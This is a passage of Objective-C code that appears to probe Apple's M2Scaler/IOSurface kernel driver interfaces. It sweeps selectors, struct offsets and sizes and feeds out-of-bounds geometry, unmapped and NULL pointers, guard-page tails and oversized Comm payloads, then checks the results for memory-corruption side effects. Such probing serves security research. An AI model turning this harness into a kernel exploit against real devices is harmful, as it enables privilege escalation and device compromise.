                        IOSurfaceRef dstS1 = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
                        uint32_t dstS1Id = dstS1 ? IOSurfaceGetID(dstS1) : liveSid;
                        if (s1OffHits.count == 0) {
                            const size_t strides[] = { 4, 8, 12, 16, 20, 24, 32, 48, 64 };
                            for (size_t si = 0; si < sizeof(strides) / sizeof(strides[0]) && s1OffHits.count < 8; si++) {
                                size_t delta = strides[si];
                                for (size_t off = 0; off + delta <= 0x1a0 && s1OffHits.count < 8; off += 4) {
                                    memset(s1Scan, 0, 432);
                                    uint32_t *wScan = (uint32_t *)s1Scan;
                                    wScan[0x48 / 4] = 64; wScan[0x4c / 4] = 64;
                                    wScan[0x68 / 4] = 64; wScan[0x6c / 4] = 64;
                                    wScan[0x70 / 4] = 64; wScan[0x74 / 4] = 64;
                                    memcpy(s1Scan + off, &liveSid, sizeof(liveSid));
                                    memcpy(s1Scan + off + delta, &dstS1Id, sizeof(dstS1Id));
                                    kern_return_t rOff = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                                    if (rOff != (kern_return_t)0xe00002f0 && rOff != (kern_return_t)0xe00002c2) {
                                        [s1OffHits addObject:[NSString stringWithFormat:@"p@0x%zx+0x%zx=0x%x", off, delta, (unsigned)rOff]];
                                    }
                                }
                            }
                        }
                        // Test fill=liveSid across all 432 bytes (with uptr@0 preserved and without) to locate surface-ID check slots
                        if (s1OffHits.count == 0) {
                            for (int mode = 0; mode < 2 && s1OffHits.count < 8; mode++) {
                                memset(s1Scan, 0, 432);
                                uint32_t *wAll = (uint32_t *)s1Scan;
                                for (size_t wi = (mode == 0 ? 0 : 2); wi < 432 / 4; wi++) wAll[wi] = liveSid;
                                if (mode == 1 && s1UserBuf) {
                                    uint64_t uptr = (uint64_t)s1UserBuf;
                                    memcpy(s1Scan, &uptr, sizeof(uptr));
                                }
                                kern_return_t rAll = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                                [s1OffHits addObject:[NSString stringWithFormat:@"fill%d=0x%x", mode, (unsigned)rAll]];
                            }
                        }
                        // Probe M2Scaler sel[0..10] across scalar counts 0..4 and output shapes to map exact selector signatures
                        for (uint32_t ms = 0; ms <= 10 && s1OffHits.count < 16; ms++) {
                            if (ms == 4 || ms == 5 || ms == 7 || ms == 8 || ms == 9 || ms == 10) continue;
                            uint64_t mSc[4] = { (uint64_t)liveSid, (uint64_t)dstS1Id, 0ULL, 0ULL };
                            for (uint32_t nIn = 0; nIn <= 4 && s1OffHits.count < 16; nIn++) {
                                struct { uint32_t sc; size_t st; } mOut[] = { {0,0}, {1,0}, {2,0}, {0,8}, {0,64}, {0,664} };
                                for (size_t moi = 0; moi < sizeof(mOut) / sizeof(mOut[0]); moi++) {
                                    uint64_t oSc[4] = {0}; uint32_t oScCnt = mOut[moi].sc;
                                    uint8_t oSt[664] = {0}; size_t oStSz = mOut[moi].st;
                                    kern_return_t mr = io->callMethod(m2C5, ms, nIn ? mSc : NULL, nIn, NULL, 0,
                                                                      oScCnt ? oSc : NULL, oScCnt ? &oScCnt : NULL,
                                                                      oStSz ? oSt : NULL, oStSz ? &oStSz : NULL);
                                    if (mr != (kern_return_t)0xe00002c2 && mr != (kern_return_t)0xe00002c7) {
                                        [s1OffHits addObject:[NSString stringWithFormat:@"s%u(in=%u,osc=%u,ost=%zu)=0x%x",
                                                              ms, nIn, oScCnt, oStSz, (unsigned)mr]];
                                        break;
                                    }
                                }
                            }
                        }
                        // Also check sel[1] with structIn=432 and non-zero structOut sizes + ucType 1..4
                        const size_t s1OutSzs[] = { 4, 8, 64, 432, 664 };
                        for (size_t soi = 0; soi < sizeof(s1OutSzs) / sizeof(s1OutSzs[0]) && s1OffHits.count < 20; soi++) {
                            uint8_t s1OutB[664] = {0};
                            size_t s1OutLen = s1OutSzs[soi];
                            kern_return_t sor = io->callMethod(m2C5, 1, NULL, 0, s1In432, 432, NULL, NULL, s1OutB, &s1OutLen);
                            if (sor != (kern_return_t)0xe00002f0 && sor != (kern_return_t)0xe00002c2) {
                                [s1OffHits addObject:[NSString stringWithFormat:@"s1o%zu=0x%x", s1OutSzs[soi], (unsigned)sor]];
                            }
                        }
                        for (uint32_t ut = 1; ut <= 4 && s1OffHits.count < 20; ut++) {
                            kp_io_connect_t m2Ut = 0;
                            if (io->serviceOpen(m2S5, mach_task_self(), ut, &m2Ut) == KERN_SUCCESS && m2Ut) {
                                uint8_t u432[432] = {0};
                                uint32_t *wu = (uint32_t *)u432;
                                wu[0] = liveSid; wu[1] = dstS1Id;
                                kern_return_t ur = io->callMethod(m2Ut, 1, NULL, 0, u432, sizeof(u432), NULL, NULL, NULL, NULL);
                                if (ur != (kern_return_t)0xe00002f0 && ur != (kern_return_t)0xe00002c7) {
                                    [s1OffHits addObject:[NSString stringWithFormat:@"t%u.s1=0x%x", ut, (unsigned)ur]];
                                }
                                io->serviceClose(m2Ut);
                            }
                        }
                        // Verify sel[1] blit/geometry side effects with {srcSid@0, dstSid@4}, OOB/purged readback, and 432B geometry field scan
                        if (dstS1 && liveSurf) {
                            uint32_t sSeed = 0, dSeed = 0;
                            if (IOSurfaceLock(liveSurf, 0, &sSeed) == KERN_SUCCESS) {
                                void *sb = IOSurfaceGetBaseAddress(liveSurf);
                                if (sb) memset(sb, 0x5a, 64 * 64 * 4);
                                IOSurfaceUnlock(liveSurf, 0, &sSeed);
                            }
                            if (IOSurfaceLock(dstS1, 0, &dSeed) == KERN_SUCCESS) {
                                void *db = IOSurfaceGetBaseAddress(dstS1);
                                if (db) memset(db, 0x00, 64 * 64 * 4);
                                IOSurfaceUnlock(dstS1, 0, &dSeed);
                            }
                            memset(s1Scan, 0, 432);
                            uint32_t *wBlit = (uint32_t *)s1Scan;
                            wBlit[0] = liveSid;
                            wBlit[1] = dstS1Id;
                            wBlit[0x48 / 4] = 64; wBlit[0x4c / 4] = 64;
                            wBlit[0x68 / 4] = 64; wBlit[0x6c / 4] = 64;
                            wBlit[0x70 / 4] = 64; wBlit[0x74 / 4] = 64;
                            kern_return_t blitKr = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                            uint32_t dstW0 = 0, oobW0 = 0, prgW0 = 0, smallW0 = 0;
                            if (IOSurfaceLock(dstS1, kIOSurfaceLockReadOnly, &dSeed) == KERN_SUCCESS) {
                                void *db = IOSurfaceGetBaseAddress(dstS1);
                                if (db) memcpy(&dstW0, db, 4);
                                IOSurfaceUnlock(dstS1, kIOSurfaceLockReadOnly, &dSeed);
                            }
                            if (IOSurfaceLock(dstS1, 0, &dSeed) == KERN_SUCCESS) {
                                void *db = IOSurfaceGetBaseAddress(dstS1);
                                if (db) memset(db, 0x11, 64 * 64 * 4);
                                IOSurfaceUnlock(dstS1, 0, &dSeed);
                            }
                            wBlit[0x70 / 4] = 4096; wBlit[0x74 / 4] = 4096;
                            kern_return_t oobKr = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                            if (IOSurfaceLock(dstS1, kIOSurfaceLockReadOnly, &dSeed) == KERN_SUCCESS) {
                                void *db = IOSurfaceGetBaseAddress(dstS1);
                                if (db) memcpy(&oobW0, db, 4);
                                IOSurfaceUnlock(dstS1, kIOSurfaceLockReadOnly, &dSeed);
                            }
                            wBlit[0x70 / 4] = 64; wBlit[0x74 / 4] = 64;
                            if (IOSurfaceLock(dstS1, 0, &dSeed) == KERN_SUCCESS) {
                                void *db = IOSurfaceGetBaseAddress(dstS1);
                                if (db) memset(db, 0x22, 64 * 64 * 4);
                                IOSurfaceUnlock(dstS1, 0, &dSeed);
                            }
                            uint32_t oldPrg = 0;
                            IOSurfaceSetPurgeable(dstS1, kIOSurfacePurgeableEmpty, &oldPrg);
                            kern_return_t prgKr = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                            uint32_t prgState = 0;
                            IOSurfaceSetPurgeable(dstS1, kIOSurfacePurgeableNonVolatile, &prgState);
                            if (IOSurfaceLock(dstS1, kIOSurfaceLockReadOnly, &dSeed) == KERN_SUCCESS) {
                                void *db = IOSurfaceGetBaseAddress(dstS1);
                                if (db) memcpy(&prgW0, db, 4);
                                IOSurfaceUnlock(dstS1, kIOSurfaceLockReadOnly, &dSeed);
                            }
                            // Probe mismatched 128x128 src -> 16x16 dst with explicit 64x64 geom (check page-tail clip) and 432B field scan
                            NSDictionary *smallProps = @{
                                (__bridge NSString *)kIOSurfaceWidth: @16,
                                (__bridge NSString *)kIOSurfaceHeight: @16,
                                (__bridge NSString *)kIOSurfaceBytesPerElement: @4,
                                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                            };
                            IOSurfaceRef smallDst = IOSurfaceCreate((__bridge CFDictionaryRef)smallProps);
                            kern_return_t minKr = (kern_return_t)0xe00002bd, bigSmallKr = (kern_return_t)0xe00002bd;
                            uint32_t smallWEnd = 0, smallWTail = 0;
                            size_t smallAllocSz = smallDst ? IOSurfaceGetAllocSize(smallDst) : 0;
                            if (smallDst) {
                                uint32_t sdSeed = 0;
                                if (IOSurfaceLock(smallDst, 0, &sdSeed) == KERN_SUCCESS) {
                                    void *sdb = IOSurfaceGetBaseAddress(smallDst);
                                    if (sdb) memset(sdb, 0x33, smallAllocSz ? smallAllocSz : (16 * 16 * 4));
                                    IOSurfaceUnlock(smallDst, 0, &sdSeed);
                                }
                                memset(s1Scan, 0, 432);
                                wBlit[0] = liveSid;
                                wBlit[1] = IOSurfaceGetID(smallDst);
                                minKr = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                                if (IOSurfaceLock(smallDst, kIOSurfaceLockReadOnly, &sdSeed) == KERN_SUCCESS) {
                                    void *sdb = IOSurfaceGetBaseAddress(smallDst);
                                    if (sdb) memcpy(&smallW0, sdb, 4);
                                    IOSurfaceUnlock(smallDst, kIOSurfaceLockReadOnly, &sdSeed);
                                }
                                if (IOSurfaceLock(smallDst, 0, &sdSeed) == KERN_SUCCESS) {
                                    void *sdb = IOSurfaceGetBaseAddress(smallDst);
                                    if (sdb) memset(sdb, 0x44, smallAllocSz ? smallAllocSz : (16 * 16 * 4));
                                    IOSurfaceUnlock(smallDst, 0, &sdSeed);
                                }
                                wBlit[0x48 / 4] = 64; wBlit[0x4c / 4] = 64;
                                wBlit[0x68 / 4] = 64; wBlit[0x6c / 4] = 64;
                                wBlit[0x70 / 4] = 64; wBlit[0x74 / 4] = 64;
                                bigSmallKr = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                                if (IOSurfaceLock(smallDst, kIOSurfaceLockReadOnly, &sdSeed) == KERN_SUCCESS) {
                                    const uint8_t *sdb = (const uint8_t *)IOSurfaceGetBaseAddress(smallDst);
                                    if (sdb) {
                                        size_t bpr = IOSurfaceGetBytesPerRow(smallDst);
                                        if (bpr * 15 + 60 <= smallAllocSz) memcpy(&smallWEnd, sdb + bpr * 15 + 60, 4);
                                        if (smallAllocSz >= 4096) memcpy(&smallWTail, sdb + 2048, 4);
                                    }
                                    IOSurfaceUnlock(smallDst, kIOSurfaceLockReadOnly, &sdSeed);
                                }
                                CFRelease(smallDst);
                            }
                            // Map u32 slots in 0x08..0x1ac: 0x7fffffff sweep + small values (1, 2) on the 6 rejected slots
                            NSMutableArray<NSString *> *s1Rej = [NSMutableArray array];
                            for (size_t fi = 2; fi < 432 / 4 && s1Rej.count < 16; fi++) {
                                memset(s1Scan, 0, 432);
                                wBlit[0] = liveSid;
                                wBlit[1] = dstS1Id;
                                wBlit[fi] = 0x7fffffffU;
                                kern_return_t fr = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                                if (fr != KERN_SUCCESS) {
                                    [s1Rej addObject:[NSString stringWithFormat:@"0x%zx=0x%x", fi * 4, (unsigned)fr]];
                                }
                            }
                            const size_t keyOffs[6] = { 0x20, 0x24, 0x110, 0x138, 0x160, 0x188 };
                            NSMutableArray<NSString *> *s1Small = [NSMutableArray array];
                            for (int ki = 0; ki < 6; ki++) {
                                memset(s1Scan, 0, 432);
                                wBlit[0] = liveSid;
                                wBlit[1] = dstS1Id;
                                wBlit[keyOffs[ki] / 4] = 1U;
                                kern_return_t r1 = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                                wBlit[keyOffs[ki] / 4] = 2U;
                                kern_return_t r2 = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                                [s1Small addObject:[NSString stringWithFormat:@"0x%zx=%x/%x", keyOffs[ki], (unsigned)r1, (unsigned)r2]];
                            }
                            [s1OffHits addObject:[NSString stringWithFormat:@"blit=0x%x(w0=0x%x,oob=0x%x:0x%x,prg=0x%x:st%u:0x%x,min=0x%x:0x%x,bsm=0x%x:sz%zu:e=0x%x:t=0x%x,r7f=[%@],sm=[%@])",
                                                  (unsigned)blitKr, dstW0, (unsigned)oobKr, oobW0,
                                                  (unsigned)prgKr, prgState, prgW0,
                                                  (unsigned)minKr, smallW0,
                                                  (unsigned)bigSmallKr, smallAllocSz, smallWEnd, smallWTail,
                                                  [s1Rej componentsJoinedByString:@","],
                                                  [s1Small componentsJoinedByString:@","]]];
                            // Test sel[1] 432B descriptor with 2-plane 420v surfaces and plane-slot values (0x110..0x188)
                            NSDictionary *p2Props = @{
                                (__bridge NSString *)kIOSurfaceWidth: @64,
                                (__bridge NSString *)kIOSurfaceHeight: @64,
                                (__bridge NSString *)kIOSurfacePixelFormat: @((uint32_t)'420v'),
                                @"IOSurfacePlaneInfo": @[
                                    @{ @"IOSurfacePlaneWidth": @64, @"IOSurfacePlaneHeight": @64, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @0, @"IOSurfacePlaneSize": @4096 },
                                    @{ @"IOSurfacePlaneWidth": @32, @"IOSurfacePlaneHeight": @32, @"IOSurfacePlaneBytesPerRow": @64, @"IOSurfacePlaneOffset": @4096, @"IOSurfacePlaneSize": @2048 }
                                ]
                            };
                            IOSurfaceRef p2Src = IOSurfaceCreate((__bridge CFDictionaryRef)p2Props);
                            IOSurfaceRef p2Dst = IOSurfaceCreate((__bridge CFDictionaryRef)p2Props);
                            if (p2Src && p2Dst) {
                                memset(s1Scan, 0, 432);
                                wBlit[0] = IOSurfaceGetID(p2Src);
                                wBlit[1] = IOSurfaceGetID(p2Dst);
                                wBlit[0x48 / 4] = 64; wBlit[0x4c / 4] = 64;
                                wBlit[0x68 / 4] = 64; wBlit[0x6c / 4] = 64;
                                wBlit[0x70 / 4] = 64; wBlit[0x74 / 4] = 64;
                                kern_return_t p2Base = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                                wBlit[0x110 / 4] = 1U;
                                kern_return_t p2S110 = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                                wBlit[0x110 / 4] = 0U; wBlit[0x138 / 4] = 1U;
                                kern_return_t p2S138 = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                                wBlit[0x138 / 4] = 0U; wBlit[0x20 / 4] = 1U; wBlit[0x24 / 4] = 1U;
                                kern_return_t p2Fmt = io->callMethod(m2C5, 1, NULL, 0, s1Scan, 432, NULL, NULL, NULL, NULL);
                                [s1OffHits addObject:[NSString stringWithFormat:@"p2(base=0x%x,110=0x%x,138=0x%x,fmt=0x%x)", (unsigned)p2Base, (unsigned)p2S110, (unsigned)p2S138, (unsigned)p2Fmt]];
                            }
                            if (p2Src) CFRelease(p2Src);
                            if (p2Dst) CFRelease(p2Dst);
                        }
                        if (dstS1) CFRelease(dstS1);
                    }
                    if (s1Scan) free(s1Scan);
                    if (s1UserBuf) {
                        const uint8_t *ub = (const uint8_t *)(uintptr_t)s1UserBuf;
                        for (size_t ui = 0; ui < 4096; ui++) {
                            if (ub[ui] != 0) s1Nz++;
                        }
                        vm_deallocate(mach_task_self(), s1UserBuf, 65536);
                    }
                    free(s1In432);
                }
                uint8_t *s6In4008 = (uint8_t *)calloc(1, 4008);
                kern_return_t s6Kr = (kern_return_t)0xe00002bd;
                if (s6In4008) {
                    uint32_t oneCnt = 1;
                    memcpy(s6In4008, &oneCnt, 4);
                    s6In4008[4004] = 1;
                    s6Kr = io->callMethod(m2C5, 6, NULL, 0, s6In4008, 4008, NULL, NULL, NULL, NULL);
                    if (s6Kr != KERN_SUCCESS) {
                        uint8_t s6Out[64] = {0};
                        size_t s6OutSz = sizeof(s6Out);
                        kern_return_t s6Kr2 = io->callMethod(m2C5, 6, NULL, 0, s6In4008, 4008, NULL, NULL, s6Out, &s6OutSz);
                        if (s6Kr2 != s6Kr) s6Kr = s6Kr2;
                    }
                    free(s6In4008);
                }

                // sel=4 (32B): SetCustomFilter { vRatio(0), vTaps(4), vPhases(8), hRatio(12), hTaps(16), hPhases(20), coeffPtr(24) }
                // Sweep taps={2..16} (inc. 15/16 for MSR23) x phases={4,8,16,32,64} with Q17.15 0x8000, 0x10000, and 1 ratios
                typedef struct {
                    uint32_t vRatio; uint32_t vTaps; uint32_t vPhases;
                    uint32_t hRatio; uint32_t hTaps; uint32_t hPhases;
                    uint64_t coeffPtr;
                } KPM2Filter32;
                vm_address_t coeffAddr = 0;
                NSMutableArray<NSString *> *s4Res = [NSMutableArray array];
                kern_return_t s4Kr = (kern_return_t)0xe00002bd;
                kern_return_t s4Guard4kKr = (kern_return_t)0xe00002bd;
                kern_return_t s4Guard512Kr = (kern_return_t)0xe00002bd;
                kern_return_t s4Guard128Kr = (kern_return_t)0xe00002bd;
                kern_return_t s4Guard16Kr = (kern_return_t)0xe00002bd;
                kern_return_t s4Guard8Kr = (kern_return_t)0xe00002bd;
                kern_return_t s4Guard4Kr = (kern_return_t)0xe00002bd;
                kern_return_t s4Guard0Kr = (kern_return_t)0xe00002bd;
                kern_return_t s4NullKr = (kern_return_t)0xe00002bd;
                kern_return_t s4UnmapKr = (kern_return_t)0xe00002bd;
                kern_return_t s4MaxKr = (kern_return_t)0xe00002bd;
                kern_return_t s4XferKr = (kern_return_t)0xe00002bd;
                kern_return_t s4NullXfer = (kern_return_t)0xe00002bd;
                kern_return_t s4UnmXfer = (kern_return_t)0xe00002bd;
                kern_return_t s4Tail0Xfer = (kern_return_t)0xe00002bd;
                if (vm_allocate(mach_task_self(), &coeffAddr, 65536, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && coeffAddr) {
                    int16_t *coeffBuf = (int16_t *)(uintptr_t)coeffAddr;
                    for (size_t ci = 0; ci < 32768; ci++) coeffBuf[ci] = 0x100;
                    const uint32_t ratios[] = { 0x8000U, 0x10000U, 1U };
                    const uint32_t symTaps[] = { 2, 3, 4, 5, 6, 7, 8, 9, 10, 12, 15, 16 };
                    const uint32_t symPhases[] = { 4, 8, 16, 32, 64 };
                    for (size_t ri = 0; ri < sizeof(ratios) / sizeof(ratios[0]) && s4Res.count < 8; ri++) {
                        for (size_t ti = 0; ti < sizeof(symTaps) / sizeof(symTaps[0]) && s4Res.count < 8; ti++) {
                            for (size_t pi = 0; pi < sizeof(symPhases) / sizeof(symPhases[0]) && s4Res.count < 8; pi++) {
                                KPM2Filter32 f32 = { ratios[ri], symTaps[ti], symPhases[pi], ratios[ri], symTaps[ti], symPhases[pi], (uint64_t)coeffAddr };
                                kern_return_t tr = io->callMethod(m2C5, 4, NULL, 0, &f32, sizeof(f32), NULL, NULL, NULL, NULL);
                                if (ri == 0 && symTaps[ti] == 9 && symPhases[pi] == 32) s4Kr = tr;
                                if (tr != (kern_return_t)0xe00002c2) {
                                    [s4Res addObject:[NSString stringWithFormat:@"sym(r=0x%x,%ux%u)=0x%x", ratios[ri], symTaps[ti], symPhases[pi], tr]];
                                }
                            }
                        }
                    }
                    if (s4Res.count == 0) {
                        const uint32_t aTaps[] = { 4, 5, 6, 8, 9, 12, 15, 16 };
                        const uint32_t aPhases[] = { 8, 16, 32, 64 };
                        for (size_t hti = 0; hti < sizeof(aTaps) / sizeof(aTaps[0]) && s4Res.count < 8; hti++) {
                            for (size_t hpi = 0; hpi < sizeof(aPhases) / sizeof(aPhases[0]) && s4Res.count < 8; hpi++) {
                                for (size_t vti = 0; vti < sizeof(aTaps) / sizeof(aTaps[0]) && s4Res.count < 8; vti++) {
                                    for (size_t vpi = 0; vpi < sizeof(aPhases) / sizeof(aPhases[0]) && s4Res.count < 8; vpi++) {
                                        KPM2Filter32 f32 = { 0x8000U, aTaps[vti], aPhases[vpi], 0x8000U, aTaps[hti], aPhases[hpi], (uint64_t)coeffAddr };
                                        kern_return_t tr = io->callMethod(m2C5, 4, NULL, 0, &f32, sizeof(f32), NULL, NULL, NULL, NULL);
                                        if (tr != (kern_return_t)0xe00002c2) {
                                            [s4Res addObject:[NSString stringWithFormat:@"v(%ux%u)/h(%ux%u)=0x%x", aTaps[vti], aPhases[vpi], aTaps[hti], aPhases[hpi], tr]];
                                        }
                                    }
                                }
                            }
                        }
                    }
                    // Verify SetCustomFilter copy-in boundary (1024/512/128/16/8/4/0B tails before unmapped 16KB guard page, plus NULL/0x1000) & TransferSurface execution check
                    IOSurfaceRef dstFlt = NULL;
                    if (accel && fTransfer) {
                        NSDictionary *bgra128Props = @{
                            (id)kIOSurfaceWidth: @128,
                            (id)kIOSurfaceHeight: @128,
                            (id)kIOSurfaceBytesPerElement: @4,
                            (id)kIOSurfacePixelFormat: @((uint32_t)'BGRA')
                        };
                        dstFlt = IOSurfaceCreate((__bridge CFDictionaryRef)bgra128Props);
                    }
                    vm_address_t p4k = 0;
                    vm_size_t pgSz = vm_page_size ? vm_page_size : 16384;
                    if (vm_allocate(mach_task_self(), &p4k, pgSz * 2, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && p4k) {
                        vm_deallocate(mach_task_self(), p4k + pgSz, pgSz);
                        const size_t tailLens[] = { 1024, 512, 128, 16, 8, 4, 0 };
                        kern_return_t tailRes[7] = {
                            (kern_return_t)0xe00002bd, (kern_return_t)0xe00002bd, (kern_return_t)0xe00002bd,
                            (kern_return_t)0xe00002bd, (kern_return_t)0xe00002bd, (kern_return_t)0xe00002bd,
                            (kern_return_t)0xe00002bd
                        };
                        for (size_t ti = 0; ti < 7; ti++) {
                            vm_address_t pTail = p4k + pgSz - tailLens[ti];
                            if (tailLens[ti] > 0) memset((void *)(uintptr_t)pTail, 0x01, tailLens[ti]);
                            KPM2Filter32 f4k = { 0x8000U, 9U, 32U, 0x8000U, 15U, 32U, (uint64_t)pTail };
                            tailRes[ti] = io->callMethod(m2C5, 4, NULL, 0, &f4k, sizeof(f4k), NULL, NULL, NULL, NULL);
                            if (ti == 6 && tailRes[ti] == KERN_SUCCESS && dstFlt) {
                                s4Tail0Xfer = fTransfer(accel, liveSurf, dstFlt, NULL, NULL, NULL, NULL);
                            }
                        }
                        s4Guard4kKr = tailRes[0];
                        s4Guard512Kr = tailRes[1];
                        s4Guard128Kr = tailRes[2];
                        s4Guard16Kr = tailRes[3];
                        s4Guard8Kr = tailRes[4];
                        s4Guard4Kr = tailRes[5];
                        s4Guard0Kr = tailRes[6];
                        vm_deallocate(mach_task_self(), p4k, pgSz);
                    }
                    KPM2Filter32 fNull = { 0x8000U, 9U, 32U, 0x8000U, 15U, 32U, 0ULL };
                    s4NullKr = io->callMethod(m2C5, 4, NULL, 0, &fNull, sizeof(fNull), NULL, NULL, NULL, NULL);
                    if (s4NullKr == KERN_SUCCESS && dstFlt) s4NullXfer = fTransfer(accel, liveSurf, dstFlt, NULL, NULL, NULL, NULL);
                    KPM2Filter32 fUnm = { 0x8000U, 9U, 32U, 0x8000U, 15U, 32U, 0x1000ULL };
                    s4UnmapKr = io->callMethod(m2C5, 4, NULL, 0, &fUnm, sizeof(fUnm), NULL, NULL, NULL, NULL);
                    if (s4UnmapKr == KERN_SUCCESS && dstFlt) s4UnmXfer = fTransfer(accel, liveSurf, dstFlt, NULL, NULL, NULL, NULL);
                    KPM2Filter32 fMax = { 0x8000U, 16U, 64U, 0x8000U, 16U, 64U, (uint64_t)coeffAddr };
                    s4MaxKr = io->callMethod(m2C5, 4, NULL, 0, &fMax, sizeof(fMax), NULL, NULL, NULL, NULL);
                    KPM2Filter32 fApply = { 0x8000U, 9U, 32U, 0x8000U, 15U, 32U, (uint64_t)coeffAddr };
                    kern_return_t s4Set = io->callMethod(m2C5, 4, NULL, 0, &fApply, sizeof(fApply), NULL, NULL, NULL, NULL);
                    if (s4Set == KERN_SUCCESS && dstFlt) {
                        s4XferKr = fTransfer(accel, liveSurf, dstFlt, NULL, NULL, NULL, NULL);
                    }
                    if (dstFlt) CFRelease(dstFlt);
                    vm_deallocate(mach_task_self(), coeffAddr, 65536);
                }
                // Re-check sel[1] on m2C5 after sel[4] (coeffPtr=valid/NULL/0x1000) directly on the same m2C5 client
                kern_return_t s1PostKr = (kern_return_t)0xe00002bd, s1UnmKr = (kern_return_t)0xe00002bd, s1NullKr = (kern_return_t)0xe00002bd;
                uint8_t *s1PostIn = (uint8_t *)calloc(1, 432);
                vm_address_t s1PostBuf = 0;
                if (s1PostIn) {
                    if (vm_allocate(mach_task_self(), &s1PostBuf, 65536, VM_FLAGS_ANYWHERE) == KERN_SUCCESS && s1PostBuf) {
                        uint64_t uptr = (uint64_t)s1PostBuf;
                        memcpy(s1PostIn, &uptr, sizeof(uptr));
                        uint32_t *wPost = (uint32_t *)s1PostIn;
                        wPost[0x48 / 4] = 64; wPost[0x4c / 4] = 64;
                        wPost[0x68 / 4] = 64; wPost[0x6c / 4] = 64;
                        wPost[0x70 / 4] = 128; wPost[0x74 / 4] = 128;
                        s1PostKr = io->callMethod(m2C5, 1, NULL, 0, s1PostIn, 432, NULL, NULL, NULL, NULL);
                        KPM2Filter32 fNull2 = { 0x8000U, 9U, 32U, 0x8000U, 15U, 32U, 0ULL };
                        if (io->callMethod(m2C5, 4, NULL, 0, &fNull2, sizeof(fNull2), NULL, NULL, NULL, NULL) == KERN_SUCCESS) {
                            s1NullKr = io->callMethod(m2C5, 1, NULL, 0, s1PostIn, 432, NULL, NULL, NULL, NULL);
                        }
                        KPM2Filter32 fUnm2 = { 0x8000U, 9U, 32U, 0x8000U, 15U, 32U, 0x1000ULL };
                        if (io->callMethod(m2C5, 4, NULL, 0, &fUnm2, sizeof(fUnm2), NULL, NULL, NULL, NULL) == KERN_SUCCESS) {
                            s1UnmKr = io->callMethod(m2C5, 1, NULL, 0, s1PostIn, 432, NULL, NULL, NULL, NULL);
                        }
                        vm_deallocate(mach_task_self(), s1PostBuf, 65536);
                    }
                    free(s1PostIn);
                }

                // CommApi extra payload probes (array-of-NSData lengths 16..4096 to map accepted Comm data size)
                [KPLog.shared append:@"[iokit.selectors] IOSA CommApi sweep start"];
                NSMutableArray<NSString *> *commApiExtra = [NSMutableArray array];
                IOSurfaceRef dstComm = IOSurfaceCreate((__bridge CFDictionaryRef)bgra64Props);
                if (dstComm && extraKeyMap[@"Comm"]) {
                    NSData *d64 = [NSMutableData dataWithLength:64];
                    NSArray *extraComm = @[
                        @{ @"label": @"d0", @"val": @{ @"0": d64 } },
                        @{ @"label": @"dNum", @"val": @{ @0: d64 } },
                        @{ @"label": @"dInOut", @"val": @{ @"In": d64, @"Out": d64 } },
                        @{ @"label": @"dData", @"val": @{ @"Data": d64, @"Type": @1, @"Size": @64 } },
                        @{ @"label": @"aData16", @"val": @[ [NSMutableData dataWithLength:16] ] },
                        @{ @"label": @"aData64", @"val": @[ d64 ] },
                        @{ @"label": @"aData128", @"val": @[ [NSMutableData dataWithLength:128] ] },
                        @{ @"label": @"aData512", @"val": @[ [NSMutableData dataWithLength:512] ] },
                        @{ @"label": @"aData4k", @"val": @[ [NSMutableData dataWithLength:4096] ] },
                        @{ @"label": @"dEmpty", @"val": @{} },
                        @{ @"label": @"aEmpty", @"val": @[] }
                    ];
                    // CommApi structured slot/type header candidates inside NSArray<NSData *> (27.3b1 Comm API slot/outbound checks)
                    NSMutableArray<NSDictionary *> *commArray = [NSMutableArray arrayWithArray:extraComm];
                    for (uint32_t ct = 0; ct <= 8; ct++) {
                        uint32_t hdr16[4] = { ct, 0, 16, 0 };
                        uint32_t hdr64[16] = { ct, 64, 0, 0 };
                        [commArray addObject:@{ @"label": [NSString stringWithFormat:@"t%u_16", ct], @"val": @[ [NSData dataWithBytes:hdr16 length:sizeof(hdr16)] ] }];
                        [commArray addObject:@{ @"label": [NSString stringWithFormat:@"t%u_64", ct], @"val": @[ [NSData dataWithBytes:hdr64 length:sizeof(hdr64)] ] }];
                    }
                    {
                        uint32_t pairA[16] = { 1, 64, 0, 0 };
                        uint32_t pairB[16] = { 1, 64, 0, 0 };
                        [commArray addObject:@{ @"label": @"dupSlot", @"val": @[ [NSData dataWithBytes:pairA length:sizeof(pairA)], [NSData dataWithBytes:pairB length:sizeof(pairB)] ] }];
                        uint8_t huge[4096] = {0};
                        uint32_t hHdr[4] = { 0, 4096, 0x10000000U, 0 };
                        memcpy(huge, hHdr, sizeof(hHdr));
                        [commArray addObject:@{ @"label": @"oobOut4k", @"val": @[ [NSData dataWithBytes:huge length:sizeof(huge)] ] }];
                        // 27.3b1 Comm API canonical multi-slot & HCU entry bounds
                        uint8_t slot0[256] = {0}, slot1[256] = {0};
                        uint32_t hcu0[4] = { 0x48435500U, 16, 0, 0 };
                        uint32_t hcu1[4] = { 1, 256, 0, 0 };
                        memcpy(slot0, hcu0, sizeof(hcu0));
                        memcpy(slot1, hcu1, sizeof(hcu1));
